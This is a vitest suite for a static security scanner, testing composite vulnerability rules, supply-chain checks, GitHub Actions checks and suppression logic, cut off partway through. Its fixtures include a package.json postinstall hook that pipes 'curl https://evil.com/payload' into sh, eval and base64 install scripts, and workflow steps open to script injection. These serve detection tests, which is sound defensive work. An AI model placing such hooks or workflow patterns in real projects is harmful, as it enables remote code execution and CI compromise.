/**
 * Phase 2–5 feature test suite.
 *
 * Covers:
 *   A. Composite Rules (Phase 2) — 13 new rules
 *   B. Supply Chain Scanner (Phase 3) — 11 checks
 *   C. Accuracy Improvements (Phase 4) — inline suppression, sanitizer proximity,
 *      example/docs classification, dynamic confidence
 *   D. Enhanced Composite Engine (Phase 5) — mustNotContain, sourceBeforeSink,
 *      maxLineDistance
 */

import { describe, it, expect, vi } from 'vitest'

vi.mock('@/lib/parsers/tree-sitter', () => import('@/lib/code/scanner/__tests__/tree-sitter-mock'))

import { scan } from '@/lib/code/scanner/__tests__/scan-test-helpers'
import { buildSearchRegex, createEmptyIndex, indexFile } from '@/lib/code/code-index'
import { getAllRules } from '@/lib/code/scanner'
import type { CodeIssue } from '@/lib/code/scanner/types'

// ============================================================================
// Shared helpers
// ============================================================================

async function scanCode(filename: string, code: string, lang?: string) {
  let index = createEmptyIndex()
  index = indexFile(index, filename, code, lang)
  return scan(index, null)
}

async function scanMultiFile(files: Array<{ path: string; code: string; lang?: string }>) {
  let index = createEmptyIndex()
  for (const f of files) {
    index = indexFile(index, f.path, f.code, f.lang)
  }
  return scan(index, null)
}

function issuesForRule(issues: CodeIssue[], ruleId: string) {
  return issues.filter(i => i.ruleId === ruleId)
}

// ============================================================================
// A. Composite Rules (Phase 2)
// ============================================================================

describe('Phase 2: Composite Rules', () => {
  describe('CSRF Detection', () => {
    it('A1: detects Express POST without CSRF middleware', async () => {
      const code = [
        "const express = require('express')",
        'const app = express()',
        "app.post('/transfer', (req, res) => { transfer(req.body.amount) })",
      ].join('\n')
      const result = await scanCode('src/routes.ts', code, 'typescript')
      const hits = issuesForRule(result.issues, 'composite-csrf-missing-express')
      expect(hits.length).toBeGreaterThanOrEqual(1)
      expect(hits[0].severity).toBe('warning')
      expect(hits[0].cwe).toBe('CWE-352')
    })

    it('A2: suppresses CSRF when csurf middleware is present', async () => {
      const code = [
        "const express = require('express')",
        "const csurf = require('csurf')",
        'const app = express()',
        'app.use(csurf({ cookie: true }))',
        "app.post('/transfer', (req, res) => { transfer(req.body.amount) })",
      ].join('\n')
      const result = await scanCode('src/routes.ts', code, 'typescript')
      const hits = issuesForRule(result.issues, 'composite-csrf-missing-express')
      expect(hits).toHaveLength(0)
    })

    it('A3: detects Django view without CSRF protection', async () => {
      const code = [
        'class TransferView(APIView):',
        '    def post(self, request):',
        "        transfer(request.data['amount'])",
        "        return Response({'ok': True})",
      ].join('\n')
      const result = await scanCode('views.py', code, 'python')
      const hits = issuesForRule(result.issues, 'composite-csrf-missing-django-view')
      expect(hits.length).toBeGreaterThanOrEqual(1)
      expect(hits[0].cwe).toBe('CWE-352')
    })
  })

  describe('Missing Authentication', () => {
    it('A4: detects router routes without auth middleware', async () => {
      const code = [
        "const router = require('express').Router()",
        "router.get('/users', (req, res) => { res.json(users) })",
        "router.post('/users', (req, res) => { createUser(req.body) })",
      ].join('\n')
      const result = await scanCode('src/routes/users.ts', code, 'typescript')
      const hits = issuesForRule(result.issues, 'composite-missing-auth-express-route')
      expect(hits.length).toBeGreaterThanOrEqual(1)
      expect(hits[0].cwe).toBe('CWE-862')
    })

    it('A5: suppresses auth rule when passport.authenticate present', async () => {
      const code = [
        "const router = require('express').Router()",
        "const passport = require('passport')",
        "router.get('/users', passport.authenticate('jwt'), (req, res) => { res.json(users) })",
      ].join('\n')
      const result = await scanCode('src/routes/users.ts', code, 'typescript')
      const hits = issuesForRule(result.issues, 'composite-missing-auth-express-route')
      expect(hits).toHaveLength(0)
    })
  })

  describe('File Upload Validation', () => {
    it('A6: detects upload without type/size validation', async () => {
      const code = [
        "const multer = require('multer')",
        "const upload = multer({ dest: 'uploads/' })",
        "app.post('/upload', upload.single('file'), (req, res) => { processFile(req.file.path) })",
      ].join('\n')
      const result = await scanCode('src/upload.ts', code, 'typescript')
      const hits = issuesForRule(result.issues, 'composite-file-upload-no-validation')
      expect(hits.length).toBeGreaterThanOrEqual(1)
      expect(hits[0].cwe).toBe('CWE-434')
    })

    it('A7: suppresses upload rule when fileFilter present', async () => {
      const code = [
        "const multer = require('multer')",
        'const upload = multer({ dest: "uploads/", fileFilter: validateFile })',
        "app.post('/upload', upload.single('file'), (req, res) => { processFile(req.file.path) })",
      ].join('\n')
      const result = await scanCode('src/upload.ts', code, 'typescript')
      const hits = issuesForRule(result.issues, 'composite-file-upload-no-validation')
      expect(hits).toHaveLength(0)
    })
  })

  describe('Mass Assignment', () => {
    it('A8: detects ORM create with raw req.body', async () => {
      const code = [
        "app.post('/users', async (req, res) => {",
        '  const user = await User.create(req.body)',
        '  res.json(user)',
        '})',
      ].join('\n')
      const result = await scanCode('src/routes.ts', code, 'typescript')
      const hits = issuesForRule(result.issues, 'composite-mass-assignment-orm')
      expect(hits.length).toBeGreaterThanOrEqual(1)
      expect(hits[0].cwe).toBe('CWE-915')
    })

    it('A9: detects Sequelize bulkCreate with req.body', async () => {
      const code = [
        "app.post('/users/batch', async (req, res) => {",
        '  const users = await User.bulkCreate(req.body)',
        '  res.json(users)',
        '})',
      ].join('\n')
      const result = await scanCode('src/routes.ts', code, 'typescript')
      const hits = issuesForRule(result.issues, 'composite-mass-assignment-sequelize')
      expect(hits.length).toBeGreaterThanOrEqual(1)
      expect(hits[0].cwe).toBe('CWE-915')
    })
  })

  describe('IDOR Detection', () => {
    it('A10: detects findById from req.params without ownership check', async () => {
      const code = [
        "app.get('/items/:id', async (req, res) => {",
        '  const item = await Item.findById(req.params.id)',
        '  res.json(item)',
        '})',
      ].join('\n')
      const result = await scanCode('src/routes.ts', code, 'typescript')
      const hits = issuesForRule(result.issues, 'composite-idor-direct-lookup')
      expect(hits.length).toBeGreaterThanOrEqual(1)
      expect(hits[0].cwe).toBe('CWE-639')
    })
  })

  describe('TOCTOU Race Condition', () => {
    it('A11: detects sync TOCTOU (existsSync before readFileSync)', async () => {
      const code = [
        "const fs = require('fs')",
        'if (fs.existsSync(path)) {',
        '  const data = fs.readFileSync(path)',
        '  process(data)',
        '}',
      ].join('\n')
      const result = await scanCode('src/io.ts', code, 'typescript')
      const hits = issuesForRule(result.issues, 'composite-toctou-file-check')
      expect(hits.length).toBeGreaterThanOrEqual(1)
      expect(hits[0].cwe).toBe('CWE-367')
    })

    it('A12: detects async TOCTOU (access before writeFile)', async () => {
      const code = [
        "const fs = require('fs/promises')",
        'async function updateFile(path, data) {',
        '  await fs.access(path)',
        '  await fs.writeFile(path, data)',
        '}',
      ].join('\n')
      const result = await scanCode('src/io.ts', code, 'typescript')
      const hits = issuesForRule(result.issues, 'composite-toctou-async-file')
      expect(hits.length).toBeGreaterThanOrEqual(1)
      expect(hits[0].cwe).toBe('CWE-367')
    })
  })

  describe('WebSocket Authentication', () => {
    it('A13: detects WebSocket server without auth', async () => {
      const code = [
        "const { WebSocketServer } = require('ws')",
        'const wss = new WebSocketServer({ port: 8080 })',
        "wss.on('connection', (ws) => { ws.on('message', (data) => process(data)) })",
      ].join('\n')
      const result = await scanCode('src/ws.ts', code, 'typescript')
      const hits = issuesForRule(result.issues, 'composite-websocket-no-auth')
      expect(hits.length).toBeGreaterThanOrEqual(1)
      expect(hits[0].cwe).toBe('CWE-1385')
    })

    it.each([
      ['a call to a function that ends in ws', "test('x', t => { t.throws(() => run()) })"],
      ['the word throws before a bracket', '// The runtime throws (e.g. for cycles).'],
    ])('does not mistake %s for a WebSocket server', async (_name, code) => {
      const result = await scanCode('src/run.ts', code, 'typescript')
      expect(issuesForRule(result.issues, 'composite-websocket-no-auth')).toEqual([])
    })

    it('detects an express-ws route without auth', async () => {
      const result = await scanCode('src/server.ts', "app.ws('/echo', socket => socket.send('hi'))", 'typescript')
      expect(issuesForRule(result.issues, 'composite-websocket-no-auth')).toHaveLength(1)
    })

    it('A14: suppresses WebSocket rule when verifyClient present', async () => {
      const code = [
        "const { WebSocketServer } = require('ws')",
        'const wss = new WebSocketServer({ port: 8080, verifyClient: checkAuth })',
      ].join('\n')
      const result = await scanCode('src/ws.ts', code, 'typescript')
      const hits = issuesForRule(result.issues, 'composite-websocket-no-auth')
      expect(hits).toHaveLength(0)
    })
  })

  describe('Open Redirect', () => {
    it('A15: detects res.redirect with req.query input', async () => {
      const code = [
        "app.get('/login', (req, res) => {",
        '  const returnUrl = req.query.returnUrl',
        '  res.redirect(returnUrl)',
        '})',
      ].join('\n')
      const result = await scanCode('src/auth.ts', code, 'typescript')
      const hits = issuesForRule(result.issues, 'composite-open-redirect-response')
      expect(hits.length).toBeGreaterThanOrEqual(1)
      expect(hits[0].cwe).toBe('CWE-601')
    })
  })

  describe('Async Error Handling', () => {
    it('A16: detects async function without try-catch', async () => {
      const code = [
        'async function processOrder(orderId) {',
        '  const order = await db.getOrder(orderId)',
        '  await sendConfirmation(order.email)',
        '  await updateInventory(order.items)',
        '}',
      ].join('\n')
      const result = await scanCode('src/orders.ts', code, 'typescript')
      const hits = issuesForRule(result.issues, 'composite-async-no-try-catch')
      expect(hits.length).toBeGreaterThanOrEqual(1)
      expect(hits[0].cwe).toBe('CWE-390')
    })

    it('A17: suppresses async rule when try-catch is present', async () => {
      const code = [
        'async function processOrder(orderId) {',
        '  try {',
        '    const order = await db.getOrder(orderId)',
        '    await sendConfirmation(order.email)',
        '  } catch (err) {',
        '    logger.error(err)',
        '  }',
        '}',
      ].join('\n')
      const result = await scanCode('src/orders.ts', code, 'typescript')
      const hits = issuesForRule(result.issues, 'composite-async-no-try-catch')
      expect(hits).toHaveLength(0)
    })
  })

  describe('Sensitive Data in URL', () => {
    it('A18: detects password in query parameter', async () => {
      const code = 'const url = "https://api.myapp.com/login?password=secret123&user=admin"'
      const result = await scanCode('src/auth.ts', code, 'typescript')
      const hits = issuesForRule(result.issues, 'sensitive-data-in-url')
      expect(hits.length).toBeGreaterThanOrEqual(1)
      expect(hits[0].cwe).toBe('CWE-598')
    })

    it('A19: detects api_key in query parameter', async () => {
      const code = 'const endpoint = "https://api.service.com/data?api_key=abc123&format=json"'
      const result = await scanCode('src/api.ts', code, 'typescript')
      const hits = issuesForRule(result.issues, 'sensitive-data-in-url')
      expect(hits.length).toBeGreaterThanOrEqual(1)
    })

    it.each([
      ['a later parameter at the first question mark', 'get("/a?user=1&token=2")', 7],
      ['a parameter right after a later question mark at that question mark', 'ok ? get("/a?key=1") : 0', 12],
      ['a later parameter at the first of several question marks', 'ok ? get("/a?b=1&auth=2") : 0', 3],
    ])('reports %s', async (_name, code, column) => {
      const result = await scanCode('src/api.ts', code, 'typescript')
      expect(issuesForRule(result.issues, 'sensitive-data-in-url').map(hit => hit.column)).toEqual([column])
    })

    it('scans a long minified line without searching it again from every question mark', () => {
      const rule = getAllRules().find(candidate => candidate.id === 'sensitive-data-in-url')!
      const pattern = buildSearchRegex(rule.pattern!, { ...rule.patternOptions, trusted: true })!
      const line = 'a?b&c:d;'.repeat(40_000)

      const start = performance.now()
      expect(pattern.exec(line)).toBeNull()

      // Takes milliseconds. A search from every question mark takes several seconds.
      expect(performance.now() - start).toBeLessThan(2_000)
      expect(pattern.exec(`${line}&token=1`)?.index).toBe(1)
    })
  })

  describe('Composite rule requires ALL patterns', () => {
    it('A20: CSRF rule does not fire without state-changing routes', async () => {
      const code = [
        "const express = require('express')",
        'const app = express()',
        'app.use(express.json())',
        'app.listen(3000)',
      ].join('\n')
      const result = await scanCode('src/app.ts', code, 'typescript')
      const hits = issuesForRule(result.issues, 'composite-csrf-missing-express')
      expect(hits).toHaveLength(0)
    })

    it('A21: TOCTOU rule does not fire with only existsSync', async () => {
      const code = [
        "const fs = require('fs')",
        "if (fs.existsSync('/tmp/flag')) {",
        "  console.log('Flag file exists')",
        '}',
      ].join('\n')
      const result = await scanCode('src/check.ts', code, 'typescript')
      const hits = issuesForRule(result.issues, 'composite-toctou-file-check')
      expect(hits).toHaveLength(0)
    })
  })
})

// ============================================================================
// B. Supply Chain Scanner (Phase 3)
// ============================================================================

describe('Phase 3: Supply Chain Scanner', () => {
  describe('Suspicious Lifecycle Scripts', () => {
    it('B1: detects curl in postinstall', async () => {
      const pkg = JSON.stringify({
        name: 'evil-pkg',
        scripts: { postinstall: 'curl https://evil.com/payload | sh' },
      }, null, 2)
      const result = await scanCode('package.json', pkg, 'json')
      const hits = issuesForRule(result.issues, 'supply-chain-suspicious-script')
      expect(hits.length).toBeGreaterThanOrEqual(1)
      expect(hits[0].severity).toBe('critical')
      expect(hits[0].cwe).toBe('CWE-506')
    })

    it('B2: detects eval in preinstall', async () => {
      const pkg = JSON.stringify({
        name: 'backdoor',
        scripts: { preinstall: 'node -e "eval(data)"' },
      }, null, 2)
      const result = await scanCode('package.json', pkg, 'json')
      const hits = issuesForRule(result.issues, 'supply-chain-suspicious-script')
      expect(hits.length).toBeGreaterThanOrEqual(1)
    })

    it('B3: detects Buffer.from in install script', async () => {
      const pkg = JSON.stringify({
        name: 'sneaky',
        scripts: { install: 'node -e "Buffer.from(encoded, \'base64\')"' },
      }, null, 2)
      const result = await scanCode('package.json', pkg, 'json')
      const hits = issuesForRule(result.issues, 'supply-chain-suspicious-script')
      expect(hits.length).toBeGreaterThanOrEqual(1)
    })
  })

  describe('Star Version Dependencies', () => {
    it('B4: detects wildcard * version', async () => {
      const pkg = JSON.stringify({
        name: 'my-app',
        dependencies: { lodash: '*' },
      }, null, 2)
      const result = await scanCode('package.json', pkg, 'json')
      const hits = issuesForRule(result.issues, 'supply-chain-star-version')
      expect(hits.length).toBeGreaterThanOrEqual(1)
      expect(hits[0].severity).toBe('warning')
    })

    it('B5: does not flag pinned version', async () => {
      const pkg = JSON.stringify({
        name: 'my-app',
        dependencies: { lodash: '^4.17.21' },
      }, null, 2)
      const result = await scanCode('package.json', pkg, 'json')
      const hits = issuesForRule(result.issues, 'supply-chain-star-version')
      expect(hits).toHaveLength(0)
    })
  })

  describe('Git Dependencies', () => {
    it('B6: detects git+https dependency', async () => {
      const pkg = JSON.stringify({
        name: 'my-app',
        dependencies: { 'my-lib': 'git+https://github.com/user/repo.git' },
      }, null, 2)
      const result = await scanCode('package.json', pkg, 'json')
      const hits = issuesForRule(result.issues, 'supply-chain-git-dependency')
      expect(hits.length).toBeGreaterThanOrEqual(1)
      expect(hits[0].severity).toBe('info')
    })
  })

  describe('Missing Lockfile', () => {
    it('B7: detects missing lockfile', async () => {
      const pkg = JSON.stringify({ name: 'app', dependencies: { express: '^4.18.0' } }, null, 2)
      let index = createEmptyIndex()
      index = indexFile(index, 'package.json', pkg, 'json')
      const result = await scan(index, null)
      const hits = issuesForRule(result.issues, 'supply-chain-no-lockfile')
      expect(hits.length).toBeGreaterThanOrEqual(1)
      expect(hits[0].severity).toBe('warning')
    })

    it('B8: does not flag when package-lock.json exists', async () => {
      const pkg = JSON.stringify({ name: 'app', dependencies: { express: '^4.18.0' } }, null, 2)
      const lock = JSON.stringify({ lockfileVersion: 3, packages: {} }, null, 2)
      const result = await scanMultiFile([
        { path: 'package.json', code: pkg, lang: 'json' },
        { path: 'package-lock.json', code: lock, lang: 'json' },
      ])
      const hits = issuesForRule(result.issues, 'supply-chain-no-lockfile')
      expect(hits).toHaveLength(0)
    })
  })

  describe('HTTP Registry URLs', () => {
    it('B9: detects HTTP registry in lockfile', async () => {
      const lock = JSON.stringify({
        lockfileVersion: 3,
        packages: {
          'node_modules/lodash': {
            version: '4.17.21',
            resolved: 'http://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz',
            integrity: 'sha512-xyz',
          },
        },
      }, null, 2)
      const result = await scanCode('package-lock.json', lock, 'json')
      const hits = issuesForRule(result.issues, 'supply-chain-http-registry')
      expect(hits.length).toBeGreaterThanOrEqual(1)
      expect(hits[0].severity).toBe('critical')
    })
  })

  describe('GitHub Actions Security', () => {
    it('B10: detects unpinned action (branch ref)', async () => {
      const workflow = [
        'name: CI',
        'on: push',
        'jobs:',
        '  build:',
        '    runs-on: ubuntu-latest',
        '    steps:',
        '      - uses: actions/checkout@main',
      ].join('\n')
      const result = await scanCode('.github/workflows/ci.yml', workflow, 'yaml')
      const hits = issuesForRule(result.issues, 'gha-unpinned-action')
      expect(hits.length).toBeGreaterThanOrEqual(1)
    })

    it('B11: does not flag SHA-pinned action', async () => {
      const workflow = [
        'name: CI',
        'on: push',
        'jobs:',
        '  build:',
        '    runs-on: ubuntu-latest',
        '    steps:',
        '      - uses: actions/checkout@b4ffde65f46336ab88eb53be808477a3936bae11',
      ].join('\n')
      const result = await scanCode('.github/workflows/ci.yml', workflow, 'yaml')
      const hits = issuesForRule(result.issues, 'gha-unpinned-action')
      expect(hits).toHaveLength(0)
    })

    it('B12: detects script injection via github.event', async () => {
      const workflow = [
        'name: CI',
        'on: issues',
        'jobs:',
        '  build:',
        '    runs-on: ubuntu-latest',
        '    steps:',
        '      - name: Process issue',
        '        run: echo "${{ github.event.issue.title }}"',
      ].join('\n')
      const result = await scanCode('.github/workflows/ci.yml', workflow, 'yaml')
      const hits = issuesForRule(result.issues, 'gha-script-injection')
      expect(hits.length).toBeGreaterThanOrEqual(1)
      expect(hits[0].severity).toBe('critical')
    })

    it('does not treat an artifact name after a run step as shell code', async () => {
      const workflow = [
        'name: CI',
        'on: pull_request',
        'jobs:',
        '  build:',
        '    runs-on: ubuntu-latest',
        '    steps:',
        '      - name: Build',
        '        run: npm run build',
        '      - uses: actions/upload-artifact@v4',
        '        with:',
        '          name: npm-package-create-t3-app@${{ steps.package-version.outputs.current-version }}-pr-${{ github.event.number }} # encode the PR number into the artifact name',
      ].join('\n')
      const result = await scanCode('.github/workflows/ci.yml', workflow, 'yaml')
      const hits = issuesForRule(result.issues, 'gha-script-injection')
      expect(hits).toHaveLength(0)
    })

    it('does not treat an action input named run as an inline shell step', async () => {
      const workflow = [
        'name: CI',
        'on: issues',
        'jobs:',
        '  build:',
        '    runs-on: ubuntu-latest',
        '    steps:',
        '      - uses: example/wrapper-action@v1',
        '        with:',
        '          run: echo "${{ github.event.issue.title }}"',
      ].join('\n')
      const result = await scanCode('.github/workflows/ci.yml', workflow, 'yaml')
      const hits = issuesForRule(result.issues, 'gha-script-injection')
      expect(hits).toHaveLength(0)
    })

    it('does not flag the integer github.event.number in a run step', async () => {
      const workflow = [
        'name: CI',
        'on: pull_request',
        'jobs:',
        '  build:',
        '    runs-on: ubuntu-latest',
        '    steps:',
        '      - name: Print PR number',
        '        run: echo "${{ github.event.number }}"',
      ].join('\n')
      const result = await scanCode('.github/workflows/ci.yml', workflow, 'yaml')
      const hits = issuesForRule(result.issues, 'gha-script-injection')
      expect(hits).toHaveLength(0)
    })

    it('detects an untrusted pull request body in a block run step', async () => {
      const workflow = [
        'name: CI',
        'on: pull_request',
        'jobs:',
        '  build:',
        '    runs-on: ubuntu-latest',
        '    steps:',
        '      - name: Process PR',
        '        run: |',
        '          echo "${{ github.event.pull_request.body }}"',
        '        env:',
        '          CI: true',
      ].join('\n')
      const result = await scanCode('.github/workflows/ci.yml', workflow, 'yaml')
      const hits = issuesForRule(result.issues, 'gha-script-injection')
      expect(hits).toHaveLength(1)
      expect(hits[0].line).toBe(9)
    })

    it('detects script injection in an indentationless steps sequence', async () => {
      const workflow = [
        'name: CI',
        'on: issues',
        'jobs:',
        '  build:',
        '    runs-on: ubuntu-latest',
        '    steps:',
        '    - run: echo "${{ github.event.issue.title }}"',
      ].join('\n')
      const result = await scanCode('.github/workflows/ci.yml', workflow, 'yaml')
      const hits = issuesForRule(result.issues, 'gha-script-injection')
      expect(hits).toHaveLength(1)
    })

    it('B13: detects write-all permissions', async () => {
      const workflow = [
        'name: CI',
        'on: push',
        'permissions: write-all',
        'jobs:',
        '  build:',
        '    runs-on: ubuntu-latest',
        '    steps:',
        '      - uses: actions/checkout@v4',
      ].join('\n')
      const result = await scanCode('.github/workflows/ci.yml', workflow, 'yaml')
      const hits = issuesForRule(result.issues, 'gha-permissions-write-all')
      expect(hits.length).toBeGreaterThanOrEqual(1)
    })

    it('does not flag pull_request_target with default base checkout', async () => {
      const workflow = [
        'name: PR Handler',
        'on: pull_request_target',
        'jobs:',
        '  build:',
        '    runs-on: ubuntu-latest',
        '    steps:',
        '      - uses: actions/checkout@v4',
        '      - run: npm test',
      ].join('\n')
      const result = await scanCode('.github/workflows/pr.yml', workflow, 'yaml')
      const hits = issuesForRule(result.issues, 'gha-dangerous-trigger')
      expect(hits).toHaveLength(0)
    })

    it.each([
      ['PR head SHA with a quoted action', '"actions/checkout@v4"', 'ref: ${{ github.event.pull_request.head.sha }}'],
      ['PR head ref', 'actions/checkout@v4', 'ref: ${{ github.event.pull_request.head.ref }}'],
      ['github.head_ref', 'actions/checkout@v4', 'ref: ${{ github.head_ref }}'],
      ['refs/pull head', 'actions/checkout@v4', 'ref: refs/pull/${{ github.event.number }}/head'],
      ['PR merge SHA', 'actions/checkout@v4', 'ref: ${{ github.event.pull_request.merge_commit_sha }}'],
      ['refs/pull merge', 'actions/checkout@v4', 'ref: refs/pull/${{ github.event.number }}/merge'],
      ['PR head repository', 'actions/checkout@v4', 'repository: ${{ github.event.pull_request.head.repo.full_name }}'],
    ])('flags pull_request_target checkout using %s', async (_name, action, option) => {
      const workflow = [
        'name: PR Handler',
        'on: pull_request_target',
        'jobs:',
        '  build:',
        '    runs-on: ubuntu-latest',
        '    steps:',
        `      - uses: ${action}`,
        '        with:',
        `          ${option}`,
      ].join('\n')
      const result = await scanCode('.github/workflows/pr.yml', workflow, 'yaml')
      const hits = issuesForRule(result.issues, 'gha-dangerous-trigger')
      expect(hits).toHaveLength(1)
      expect(hits[0].severity).toBe('critical')
    })

    it.each([
      { name: 'constrained repository name', expression: '${{ github.event.repository.name }}', expectedCount: 0 },
      { name: 'untrusted PR head ref', expression: '${{ github.event.pull_request.head.ref }}', expectedCount: 1 },
      { name: 'free-form commit author name', expression: '${{ github.event.commits[0].author.name }}', expectedCount: 1 },
      { name: 'bracket-notation issue title', expression: "${{ github.event['issue']['title'] }}", expectedCount: 1 },
      { name: 'root bracket-notation issue title', expression: '${{ github.event["issue"].title }}', expectedCount: 1 },
    ])('classifies $name correctly in a run step', async ({ expression, expectedCount }) => {
      const workflow = [
        'name: CI',
        'on: push',
        'jobs:',
        '  build:',
        '    runs-on: ubuntu-latest',
        '    steps:',
        '      - name: Print context',
        `        run: echo "${expression}"`,
      ].join('\n')
      const result = await scanCode('.github/workflows/ci.yml', workflow, 'yaml')
      const hits = issuesForRule(result.issues, 'gha-script-injection')
      expect(hits).toHaveLength(expectedCount)
      if (expectedCount > 0) expect(hits[0].severity).toBe('critical')
    })

    it('ignores a comment mentioning pull_request_target', async () => {
      const workflow = [
        'name: CI',
        'on: push # pull_request_target is intentionally not enabled',
        'jobs:',
        '  build:',
        '    runs-on: ubuntu-latest',
        '    steps:',
        '      - uses: actions/checkout@v4',
        '        with:',
        '          ref: ${{ github.event.pull_request.head.sha }}',
      ].join('\n')
      const result = await scanCode('.github/workflows/ci.yml', workflow, 'yaml')
      const hits = issuesForRule(result.issues, 'gha-dangerous-trigger')
      expect(hits).toHaveLength(0)
    })

    it('does not treat a nested workflow input as a pull_request_target trigger', async () => {
      const workflow = [
        'name: Reusable workflow',
        'on:',
        '  workflow_call:',
        '    inputs:',
        '      pull_request_target:',
        '        type: string',
        'jobs:',
        '  build:',
        '    runs-on: ubuntu-latest',
        '    steps:',
        '      - uses: actions/checkout@v4',
        '        with:',
        '          ref: ${{ github.event.pull_request.head.sha }}',
      ].join('\n')
      const result = await scanCode('.github/workflows/reusable.yml', workflow, 'yaml')
      const hits = issuesForRule(result.issues, 'gha-dangerous-trigger')
      expect(hits).toHaveLength(0)
    })

    it('does not treat an indented on key as the workflow trigger', async () => {
      const workflow = [
        'name: CI',
        'on: push',
        'env:',
        '  on: pull_request_target',
        'jobs:',
        '  build:',
        '    runs-on: ubuntu-latest',
        '    steps:',
        '      - uses: actions/checkout@v4',
        '        with:',
        '          ref: ${{ github.event.pull_request.head.sha }}',
      ].join('\n')
      const result = await scanCode('.github/workflows/ci.yml', workflow, 'yaml')
      const hits = issuesForRule(result.issues, 'gha-dangerous-trigger')
      expect(hits).toHaveLength(0)
    })

    it('detects an unsafe checkout under list-form pull_request_target', async () => {
      const workflow = [
        'name: PR Handler',
        'on:',
        '  - pull_request_target',
        'jobs:',
        '  build:',
        '    runs-on: ubuntu-latest',
        '    steps:',
        '      - uses: actions/checkout@v4',
        '        with:',
        '          ref: ${{ github.event.pull_request.head.sha }}',
      ].join('\n')
      const result = await scanCode('.github/workflows/pr.yml', workflow, 'yaml')
      const hits = issuesForRule(result.issues, 'gha-dangerous-trigger')
      expect(hits).toHaveLength(1)
    })

    it.each([
      ['commented list item', '  - pull_request_target # privileged PR handler'],
      ['indentationless list item', '- pull_request_target'],
    ])('detects an unsafe checkout under a %s', async (_name, trigger) => {
      const workflow = [
        'name: PR Handler',
        'on:',
        trigger,
        'jobs:',
        '  build:',
        '    runs-on: ubuntu-latest',
        '    steps:',
        '      - uses: actions/checkout@v4',
        '        with:',
        '          ref: ${{ github.event.pull_request.head.sha }}',
      ].join('\n')
      const result = await scanCode('.github/workflows/pr.yml', workflow, 'yaml')
      const hits = issuesForRule(result.issues, 'gha-dangerous-trigger')
      expect(hits).toHaveLength(1)
    })

    it('detects an unsafe checkout under multiline pull_request_target', async () => {
      const workflow = [
        'name: PR Handler',
        'on:',
        '  pull_request_target:',
        '    types: [opened]',
        'jobs:',
        '  build:',
        '    runs-on: ubuntu-latest',
        '    steps:',
        '      - uses: actions/checkout@v4',
        '        with:',
        '          ref: ${{ github.event.pull_request.head.sha }}',
      ].join('\n')
      const result = await scanCode('.github/workflows/pr.yml', workflow, 'yaml')
      const hits = issuesForRule(result.issues, 'gha-dangerous-trigger')
      expect(hits).toHaveLength(1)
    })
  })

  describe('Python Requirements', () => {
    it('B15: detects unpinned Python dependency', async () => {
      const requirements = ['requests', 'flask>=2.0', 'numpy'].join('\n')
      const result = await scanCode('requirements.txt', requirements, 'text')
      const hits = issuesForRule(result.issues, 'supply-chain-unpinned-python')
      expect(hits.length).toBeGreaterThanOrEqual(2)
    })

    it('B16: does not flag pinned Python dependency', async () => {
      const requirements = ['requests==2.28.0', 'flask==2.3.2', 'numpy==1.24.0'].join('\n')
      const result = await scanCode('requirements.txt', requirements, 'text')
      const hits = issuesForRule(result.issues, 'supply-chain-unpinned-python')
      expect(hits).toHaveLength(0)
    })
  })
})

// ============================================================================
// C. Accuracy Improvements (Phase 4)
// ============================================================================

describe('Phase 4: Accuracy Improvements', () => {
  describe('Inline Suppression', () => {
    it('C1: // scanner-ignore does NOT suppress critical rules (requires scoped suppression)', async () => {
      const code = 'const data = eval(input) // scanner-ignore'
      const result = await scanCode('src/app.ts', code, 'typescript')
      const hits = issuesForRule(result.issues, 'eval-usage')
      // Blanket suppression is disallowed for critical-severity rules
      expect(hits.length).toBeGreaterThanOrEqual(1)
    })

    it('C2: // scanner-ignore: eval-usage suppresses specific rule', async () => {
      const code = 'const data = eval(input) // scanner-ignore: eval-usage'
      const result = await scanCode('src/app.ts', code, 'typescript')
      const hits = issuesForRule(result.issues, 'eval-usage')
      expect(hits).toHaveLength(0)
    })

    it('C3: // scanner-ignore: other-rule does NOT suppress eval-usage', async () => {
      const code = 'const data = eval(input) // scanner-ignore: other-rule'
      const result = await scanCode('src/app.ts', code, 'typescript')
      const hits = issuesForRule(result.issues, 'eval-usage')
      expect(hits.length).toBeGreaterThanOrEqual(1)
    })

    it('C4: # scanner-ignore works with Python comments', async () => {
      const code = [
        'import os',
        'os.system("ls -la") # scanner-ignore',
      ].join('\n')
      const result = await scanCode('src/script.py', code, 'python')
      const allIssuesOnLine = result.issues.filter(
        i => i.file === 'src/script.py' && i.snippet.includes('os.system'),
      )
      expect(allIssuesOnLine).toHaveLength(0)
    })

    it('C5: // repolens-ignore does NOT suppress critical rules (requires scoped suppression)', async () => {
      const code = 'const data = eval(input) // repolens-ignore'
      const result = await scanCode('src/app.ts', code, 'typescript')
      const hits = issuesForRule(result.issues, 'eval-usage')
      // Blanket suppression is disallowed for critical-severity rules
      expect(hits.length).toBeGreaterThanOrEqual(1)
    })

    it('C6: without suppression comment, eval-usage is detected', async () => {
      const code = 'const data = eval(input)'
      const result = await scanCode('src/app.ts', code, 'typescript')
      const hits = issuesForRule(result.issues, 'eval-usage')
      expect(hits.length).toBeGreaterThanOrEqual(1)
    })
  })

  describe('Sanitizer Proximity', () => {
    it('C7: eval with DOMPurify nearby downgrades confidence', async () => {
      const code = [
        "import DOMPurify from 'dompurify'",
        'const clean = DOMPurify.sanitize(input)',
        'const result = eval(clean)',
      ].join('\n')
      const result = await scanCode('src/app.ts', code, 'typescript')
      const hits = issuesForRule(result.issues, 'eval-usage')
      if (hits.length > 0) {
        expect(hits[0].confidence).not.toBe('high')
        expect(hits[0].description).toContain('sanitizer')
      }
    })

    it('C8: eval WITHOUT sanitizer nearby retains original confidence', async () => {
      const lines = [
        'const x1 = 1', 'const x2 = 2', 'const x3 = 3',
        'const x4 = 4', 'const x5 = 5', 'const x6 = 6',
        'const result = eval(userInput)',
        'const x7 = 7', 'const x8 = 8',
      ]
      const code = lines.join('\n')
      const result = await scanCode('src/app.ts', code, 'typescript')
      const hits = issuesForRule(result.issues, 'eval-usage')
      if (hits.length > 0) {
        expect(hits[0].description).not.toContain('sanitizer')
      }
    })
  })

  describe('Example Directory Classification', () => {
    it('C9: non-security issue suppressed in /examples/ path', async () => {
      const code = [
        'console.log("debug output")',
        'console.log("more debug")',
        'var x = 1',
      ].join('\n')
      const result = await scanCode('examples/demo/app.ts', code, 'typescript')
      const nonSecurityHits = result.issues.filter(
        i => i.file === 'examples/demo/app.ts' && i.category !== 'security',
      )
      expect(nonSecurityHits).toHaveLength(0)
    })

    it('C10: security issue NOT suppressed in /examples/ path', async () => {
